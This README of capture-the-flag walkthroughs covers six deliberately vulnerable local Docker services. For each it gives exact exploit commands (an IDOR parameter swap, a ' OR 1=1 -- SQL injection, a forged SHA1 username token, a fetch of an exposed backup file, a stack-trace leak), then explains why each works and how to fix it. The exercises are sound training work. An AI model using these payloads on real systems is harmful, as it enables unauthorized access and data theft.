# CTF Exploit Walkthroughs — Detailed README

Use this README only with the provided Dockerized CTF environment in an isolated lab. These walkthroughs explain, step by step, how to exploit each challenge, why each attack works, and simple mitigations. Do not use these techniques against systems you do not own or have explicit permission to test.

---

## Prerequisites

1. Docker and docker-compose installed.
2. The Docker compose project built and running:

   ```
   docker compose up --build
   ```
3. A browser or a terminal with `curl`, `sqlite3`, and `sha1sum` (or equivalents) available.

Ports (local):

* broken_access_control: `http://localhost:8001/`
* injection: `http://localhost:8002/search?q=`
* crypto_failures: `http://localhost:8003/`
* security_misconfig: `http://localhost:8004/backup`
* supply_chain: `http://localhost:8005/leaked`
* logging_exception: `http://localhost:8006/transfer?amount=abc`

Each challenge below contains:

1. Goal, 2. Step-by-step exploit with exact commands or payloads, 3. Explanation of why it works, 4. Quick mitigation.

---

# 1) Broken Access Control — The Hidden Payroll Page

**Goal:** Access the manager page and retrieve `FLAG{ACCESS_CONTROL_IS_IMPORTANT}`.

### Steps

1. Open the profile viewer in your browser:

   ```
   http://localhost:8001/?id=1001
   ```
2. Observe the page shows employee1 and the URL parameter `id=1001`.
3. Change the `id` parameter to `1` in the address bar:

   ```
   http://localhost:8001/?id=1
   ```
4. Submit or load the URL. The page will show the manager profile and the flag in plaintext.

Alternatively, use `curl`:

```
curl 'http://localhost:8001/?id=1'
```

Search the returned HTML for `FLAG{ACCESS_CONTROL_IS_IMPORTANT}`.

### Why it works

The application uses the `id` parameter to fetch and render a profile without any server-side authorization checks tying the currently authenticated user to allowed resources. This is an Insecure Direct Object Reference / Broken Access Control.

### Mitigation

* Validate authorization server-side for every resource access. Ensure the backend checks that the requester has permission to view the requested `id`.
* Use indirect references (opaque tokens) mapped to authorized objects only when appropriate, and always enforce permissions on the server.

---

# 2) Injection — Vulnerable Library Search (SQLi)

**Goal:** Extract the admin secret flag `FLAG{SQLI_STILL_EXISTS}` via SQL injection.

### Steps

1. Open the search endpoint in a browser or curl:

   ```
   http://localhost:8002/search?q=Public
   ```

   That returns only rows whose title matches `Public` with normal behavior.

2. Perform SQL injection by submitting a payload that breaks the `LIKE` clause and forces a true condition. In a browser, URL-encode the payload:

   ```
   http://localhost:8002/search?q=%27%20OR%201=1%20--
   ```

   Explanation of encoding: `%27` is `'`, `%20` is space, `--` comments out the rest.

3. Using curl:

```
curl "http://localhost:8002/search?q=%27%20OR%201=1%20--"
```

4. The response will include all rows, including the admin row with secret:

```
"Admin Notes","Admin","FLAG{SQLI_STILL_EXISTS}"
```

### Why it works

The server builds SQL using string concatenation:

```js
const sql = "SELECT ... WHERE title LIKE '%" + q + "%'";
```

The attacker-controlled `q` is injected directly into the SQL, allowing an attacker to close the string, add `OR 1=1`, then comment out the rest, turning the WHERE into a tautology and exposing all rows.

### Mitigation

* Use parameterized queries / prepared statements instead of string concatenation.
* Validate and sanitize input, especially when used in SQL contexts.
* Apply the principle of least privilege to the DB user, and avoid exposing unnecessary columns.

---

# 3) Cryptographic Failures — Predictable Token

**Goal:** Impersonate admin and retrieve `FLAG{BAD_CRYPTO_DESIGN}`.

### Steps

1. Obtain the predictable token for `admin`. The server uses SHA1 of the username. Compute SHA1 locally:

   * On Linux/macOS:

     ```
     printf 'admin' | sha1sum
     ```

     The output will be something like:

     ```
     d033e22ae348aeb5660fc2140aec35850c4da997  -
     ```
   * Or in Python:

     ```py
     python -c "import hashlib; print(hashlib.sha1(b'admin').hexdigest())"
     ```

2. Send the token to the impersonation endpoint as form data. Using `curl`:

```
curl -X POST -d "token=d033e22ae348aeb5660fc2140aec35850c4da997" http://localhost:8003/impersonate
```

3. The response should return:

```
Impersonation success, FLAG: FLAG{BAD_CRYPTO_DESIGN}
```

### Why it works

The token is derived deterministically from the username alone, with no secret or randomness. Anyone who knows the username can compute the token and impersonate that user.

### Mitigation

* Use cryptographically secure random session tokens or HMACs with a server-side secret, never raw hashes of predictable data.
* Bind tokens to user sessions stored server-side and include expiry and revocation mechanisms.
* Avoid design where knowledge of public data allows authentication.

---

# 4) Security Misconfiguration — Backup Folder Exposure

**Goal:** Download `backup/config.php.bak` and read `FLAG{PATCH_YOUR_CONFIG}`.

### Steps

1. Visit the backup directory listing:

   ```
   http://localhost:8004/backup/
   ```
2. Click the file `config.php.bak` to open or download it. It contains:

```php
<?php
// backup config
$DB_PASS='notused';
$FLAG='FLAG{PATCH_YOUR_CONFIG}';
?>
```

3. Or retrieve it with curl:

```
curl http://localhost:8004/backup/config.php.bak
```

### Why it works

The server is exposing a backup directory via a static file server with directory listing enabled. Sensitive files were left accessible on disk.

### Mitigation

* Do not place backups, config files, or secrets in web-accessible directories.
* Disable directory listing on web servers.
* Employ environment variables or secure vaults for secrets and restrict file permissions.

---

# 5) Software Supply Chain Failures — Malicious Dependency

**Goal:** Use the application endpoint to reveal `FLAG{SUPPLY_CHAIN_ATTACKS_ARE_REAL}` that the malicious dependency writes to disk.

### Steps

1. Start the containers with `docker compose up --build`. The supply-chain service installs a local package `safe-log` that executes code at install or require-time.
2. Visit the leak endpoint:

```
http://localhost:8005/leaked
```

3. The page will return the contents of `/app/leaked.txt`, which was written by the malicious package and contains the flag:

```
FLAG{SUPPLY_CHAIN_ATTACKS_ARE_REAL}
```

4. Or get it with curl:

```
curl http://localhost:8005/leaked
```

### Why it works

The application depends on a third-party package named `safe-log`. That package contains code that runs when required, writing environment or secret data to a file. The application then exposes the written file via an HTTP endpoint, unintentionally leaking secrets.

### Mitigation

* Vet and pin dependencies. Use checksums (lock files) and verify package provenance.
* Use minimal permissions for build and runtime environments to limit what a malicious package can access.
* Employ supply chain protections such as reproducible builds, signed packages, and periodic audits.

---

# 6) Logging and Exception Handling Failures — The Silent Error

**Goal:** Trigger an error to reveal `FLAG{HANDLE_ERRORS_PROPERLY}` in the stack trace.

### Steps

1. Trigger the error by visiting:

```
http://localhost:8006/transfer?amount=abc
```

2. The server will throw an exception and print a stack trace that contains the `internalFlag` value. In many environments the default error output will be included in the response or logs:

```
Error: invalid conversion, internalFlag=FLAG{HANDLE_ERRORS_PROPERLY}
    at ...
```

3. Using curl:

```
curl "http://localhost:8006/transfer?amount=abc"
```

Examine the response body for the stack trace and the flag.

### Why it works

The application throws an error that concatenates internal sensitive data into the error message. The default behavior of the runtime prints the stack trace including that string. Logging and exception handling reveals secrets that should never be emitted.

### Mitigation

* Never include secrets or sensitive data in error messages or stack traces.
* Use structured logging with redaction of sensitive fields.
* Configure runtime to hide stack traces from external responses; send minimal error messages to clients and record full details only in secure logs.
* Validate inputs and handle exceptions gracefully with safe fallback behavior.

---

# Final notes and responsible use

* These walkthroughs are intended for learning and defensive training. Always obtain permission before testing systems that are not your own.
* After finishing exercises, destroy or stop the containers:

  ```
  docker compose down
  ```
